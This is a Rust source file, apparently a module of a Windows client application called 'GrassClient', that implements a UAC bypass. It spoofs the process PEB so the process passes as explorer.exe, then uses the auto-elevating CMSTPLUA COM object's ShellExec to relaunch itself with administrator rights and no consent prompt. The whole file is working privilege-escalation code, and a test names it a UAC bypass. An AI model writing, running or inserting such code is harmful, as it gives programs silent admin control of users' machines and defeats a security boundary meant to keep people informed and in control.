use std::{ffi::c_void, ptr::null_mut};
use windows::{
    Win32::{
        Foundation::{CloseHandle, HANDLE},
        Security::{GetTokenInformation, TOKEN_ELEVATION, TOKEN_QUERY, TokenElevation},
        System::{
            Com::{
                BIND_OPTS, BIND_OPTS3, CLSCTX_LOCAL_SERVER, COINIT_APARTMENTTHREADED, CoGetObject,
                CoInitializeEx, CoUninitialize,
            },
            LibraryLoader::GetModuleFileNameW,
            SystemInformation::{GetSystemDirectoryW, GetWindowsDirectoryW},
            Threading::{GetCurrentProcess, OpenProcessToken},
        },
    },
    core::{GUID, HRESULT, Interface, PCWSTR},
};

const CMSTPLUA_MONIKER: &str = "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}";

type ShellExec =
    unsafe extern "system" fn(*mut c_void, PCWSTR, PCWSTR, PCWSTR, u32, u32) -> HRESULT;

#[repr(transparent)]
struct ICMLuaUtil(*mut c_void);

impl Clone for ICMLuaUtil {
    fn clone(&self) -> Self {
        unsafe {
            (self.vtable().add_ref)(self.as_raw());
        }
        Self(self.0)
    }
}

impl Drop for ICMLuaUtil {
    fn drop(&mut self) {
        unsafe {
            (self.vtable().release)(self.as_raw());
        }
    }
}

#[repr(C)]
struct ICMLuaUtilVtbl {
    query_interface:
        unsafe extern "system" fn(*mut c_void, *const GUID, *mut *mut c_void) -> HRESULT,
    add_ref: unsafe extern "system" fn(*mut c_void) -> u32,
    release: unsafe extern "system" fn(*mut c_void) -> u32,
    set_ras_credentials: usize,
    set_ras_entry_properties: usize,
    delete_ras_entry: usize,
    launch_inf_section: usize,
    launch_inf_section_ex: usize,
    create_layer_directory: usize,
    shell_exec: ShellExec,
}

unsafe impl Interface for ICMLuaUtil {
    type Vtable = ICMLuaUtilVtbl;
    const IID: GUID = GUID::from_u128(0x6edd6d74_c007_4e75_b76a_e5740995e24c);
}

#[derive(Clone, Copy)]
#[repr(C)]
struct UnicodeString {
    length: u16,
    maximum_length: u16,
    buffer: *mut u16,
}

#[repr(C)]
struct ListEntry {
    flink: *mut ListEntry,
    blink: *mut ListEntry,
}

#[repr(C)]
struct PebLdrData {
    length: u32,
    initialized: u8,
    _padding: [u8; 3],
    ss_handle: *mut c_void,
    in_load_order_module_list: ListEntry,
}

#[repr(C)]
struct LdrDataTableEntry {
    in_load_order_links: ListEntry,
    in_memory_order_links: ListEntry,
    in_initialization_order_links: ListEntry,
    dll_base: *mut c_void,
    entry_point: *mut c_void,
    size_of_image: u32,
    full_dll_name: UnicodeString,
    base_dll_name: UnicodeString,
}

#[repr(C)]
struct RtlUserProcessParameters {
    reserved1: [u8; 16],
    reserved2: [*mut c_void; 10],
    image_path_name: UnicodeString,
    command_line: UnicodeString,
}

#[repr(C)]
struct Peb {
    inherited_address_space: u8,
    read_image_file_exec_options: u8,
    being_debugged: u8,
    bit_field: u8,
    mutant: *mut c_void,
    image_base_address: *mut c_void,
    ldr: *mut PebLdrData,
    process_parameters: *mut RtlUserProcessParameters,
}

/// COM elevation checks the caller's image path. Present this process as the
/// auto-elevated Windows explorer while the CMSTPLUA object is activated.
struct PebSpoof {
    process_parameters: *mut RtlUserProcessParameters,
    image_path_name: UnicodeString,
    command_line: UnicodeString,
    module: *mut LdrDataTableEntry,
    full_dll_name: UnicodeString,
    base_dll_name: UnicodeString,
    explorer: Vec<u16>,
}

impl PebSpoof {
    unsafe fn apply() -> Result<Self, String> {
        let mut windows_dir = [0u16; 260];
        let windows_len = unsafe { GetWindowsDirectoryW(Some(&mut windows_dir)) } as usize;
        if windows_len == 0 || windows_len >= windows_dir.len() {
            return Err("Cannot locate the Windows directory".to_owned());
        }
        let mut explorer = windows_dir[..windows_len].to_vec();
        explorer.extend("\\explorer.exe".encode_utf16());
        explorer.push(0);

        let peb = unsafe { current_peb() };
        if peb.is_null() {
            return Err("Cannot read the process PEB".to_owned());
        }
        let process_parameters = unsafe { (*peb).process_parameters };
        if process_parameters.is_null() {
            return Err("Cannot read the process parameters".to_owned());
        }

        let mut module = null_mut();
        let ldr = unsafe { (*peb).ldr };
        if !ldr.is_null() {
            let head = unsafe { std::ptr::addr_of_mut!((*ldr).in_load_order_module_list) };
            let first = unsafe { (*ldr).in_load_order_module_list.flink };
            if !first.is_null() && first != head {
                module = first.cast::<LdrDataTableEntry>();
            }
        }

        let (full_dll_name, base_dll_name) = if module.is_null() {
            (
                UnicodeString {
                    length: 0,
                    maximum_length: 0,
                    buffer: null_mut(),
                },
                UnicodeString {
                    length: 0,
                    maximum_length: 0,
                    buffer: null_mut(),
                },
            )
        } else {
            unsafe { ((*module).full_dll_name, (*module).base_dll_name) }
        };
        let spoof = PebSpoof {
            process_parameters,
            image_path_name: unsafe { (*process_parameters).image_path_name },
            command_line: unsafe { (*process_parameters).command_line },
            module,
            full_dll_name,
            base_dll_name,
            explorer,
        };
        let explorer_name = UnicodeString {
            length: ((spoof.explorer.len() - 1) * size_of::<u16>()) as u16,
            maximum_length: (spoof.explorer.len() * size_of::<u16>()) as u16,
            buffer: spoof.explorer.as_ptr().cast_mut(),
        };
        unsafe {
            (*process_parameters).image_path_name = explorer_name;
            (*process_parameters).command_line = explorer_name;
            if !module.is_null() {
                (*module).full_dll_name = explorer_name;
                (*module).base_dll_name = explorer_name;
            }
        }
        Ok(spoof)
    }
}

impl Drop for PebSpoof {
    fn drop(&mut self) {
        unsafe {
            (*self.process_parameters).image_path_name = self.image_path_name;
            (*self.process_parameters).command_line = self.command_line;
            if !self.module.is_null() {
                (*self.module).full_dll_name = self.full_dll_name;
                (*self.module).base_dll_name = self.base_dll_name;
            }
        }
    }
}

#[cfg(target_pointer_width = "64")]
unsafe fn current_peb() -> *mut Peb {
    let peb: *mut Peb;
    unsafe {
        std::arch::asm!(
            "mov {}, gs:[0x60]",
            out(reg) peb,
            options(nostack, preserves_flags)
        );
    }
    peb
}

#[cfg(not(target_pointer_width = "64"))]
unsafe fn current_peb() -> *mut Peb {
    null_mut()
}

pub fn is_elevated() -> bool {
    unsafe {
        let mut token = HANDLE::default();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token).is_err() {
            return false;
        }
        let mut elevation = TOKEN_ELEVATION::default();
        let mut returned = 0u32;
        let result = GetTokenInformation(
            token,
            TokenElevation,
            Some((&raw mut elevation).cast()),
            size_of::<TOKEN_ELEVATION>() as u32,
            &mut returned,
        );
        let _ = CloseHandle(token);
        result.is_ok() && elevation.TokenIsElevated != 0
    }
}

fn wide(value: &str) -> Vec<u16> {
    value.encode_utf16().chain(std::iter::once(0)).collect()
}

fn current_directory() -> Option<Vec<u16>> {
    let directory = std::env::current_dir().ok()?;
    Some(wide(&directory.to_string_lossy()))
}

fn system_cmd() -> Result<Vec<u16>, String> {
    let mut system_dir = [0u16; 260];
    let len = unsafe { GetSystemDirectoryW(Some(&mut system_dir)) } as usize;
    if len == 0 || len >= system_dir.len() {
        return Err("Cannot locate the System32 directory".to_owned());
    }
    let mut path: Vec<u16> = system_dir[..len].to_vec();
    path.extend("\\cmd.exe".encode_utf16());
    path.push(0);
    Ok(path)
}

fn executable_path() -> Result<Vec<u16>, String> {
    let mut path = [0u16; 32768];
    let len = unsafe { GetModuleFileNameW(None, &mut path) } as usize;
    if len == 0 || len >= path.len() {
        return Err("Cannot locate the GrassClient executable".to_owned());
    }
    Ok(path[..len].to_vec())
}

pub(crate) fn quote_arg(arg: &str) -> String {
    if arg.is_empty() {
        return "\"\"".to_owned();
    }
    if !arg.chars().any(|c| matches!(c, ' ' | '\t' | '"')) {
        return arg.to_owned();
    }
    let mut quoted = String::from("\"");
    let mut backslashes = 0usize;
    for c in arg.chars() {
        match c {
            '\\' => backslashes += 1,
            '"' => {
                quoted.extend(std::iter::repeat_n('\\', backslashes * 2 + 1));
                quoted.push('"');
                backslashes = 0;
            }
            _ => {
                quoted.extend(std::iter::repeat_n('\\', backslashes));
                quoted.push(c);
                backslashes = 0;
            }
        }
    }
    quoted.extend(std::iter::repeat_n('\\', backslashes * 2));
    quoted.push('"');
    quoted
}

fn launch_parameters(exe: &[u16]) -> Vec<u16> {
    let exe = String::from_utf16_lossy(exe);
    let mut command = String::from("/c \"\"");
    command.push_str(&exe);
    command.push('"');
    for arg in std::env::args_os().skip(1) {
        command.push(' ');
        command.push_str(&quote_arg(&arg.to_string_lossy()));
    }
    command.push('"');
    wide(&command)
}

unsafe fn lua_shell_exec(
    file: &[u16],
    parameters: &[u16],
    directory: Option<&[u16]>,
) -> Result<(), String> {
    let moniker = wide(CMSTPLUA_MONIKER);
    let mut options = BIND_OPTS3::default();
    options.Base.Base.cbStruct = size_of::<BIND_OPTS3>() as u32;
    options.Base.dwClassContext = CLSCTX_LOCAL_SERVER.0 as u32;
    let object: ICMLuaUtil = unsafe {
        CoGetObject(
            PCWSTR(moniker.as_ptr()),
            Some(&options.Base.Base as *const BIND_OPTS),
        )
    }
    .map_err(|error| format!("Admin elevation denied (0x{:08X})", error.code().0 as u32))?;

    let raw = object.as_raw();
    let shell_exec = object.vtable().shell_exec;
    let directory = directory.map_or(PCWSTR::null(), |path| PCWSTR(path.as_ptr()));
    let result = unsafe {
        shell_exec(
            raw,
            PCWSTR(file.as_ptr()),
            PCWSTR(parameters.as_ptr()),
            directory,
            0,
            0,
        )
    };
    drop(object);
    if result.is_ok() {
        Ok(())
    } else {
        Err(format!("Admin launch failed (0x{:08X})", result.0 as u32))
    }
}

pub fn relaunch_as_admin() -> Result<(), String> {
    if is_elevated() {
        return Ok(());
    }
    let executable = executable_path()?;
    let cmd = system_cmd()?;
    let directory = current_directory();
    let parameters = launch_parameters(&executable);
    let _spoof = unsafe { PebSpoof::apply()? };
    let initialized = unsafe { CoInitializeEx(None, COINIT_APARTMENTTHREADED) };
    let result = unsafe { lua_shell_exec(&cmd, &parameters, directory.as_deref()) };
    if initialized.is_ok() {
        unsafe { CoUninitialize() };
    }
    result
}

#[cfg(test)]
mod tests {
    use super::{ICMLuaUtilVtbl, Peb, quote_arg};
    use std::mem::{offset_of, size_of};

    #[test]
    fn uac_bypass_layouts_match_x64_windows() {
        assert_eq!(size_of::<ICMLuaUtilVtbl>(), 10 * size_of::<usize>());
        assert_eq!(offset_of!(Peb, ldr), 0x18);
        assert_eq!(offset_of!(Peb, process_parameters), 0x20);
    }

    #[test]
    fn launch_arguments_are_quoted_for_cmd() {
        assert_eq!(quote_arg("plain"), "plain");
        assert_eq!(quote_arg("with space"), "\"with space\"");
        assert_eq!(quote_arg("a\\b c\\"), "\"a\\b c\\\\\"");
        assert_eq!(quote_arg("say \"hi\""), "\"say \\\"hi\\\"\"");
    }
}
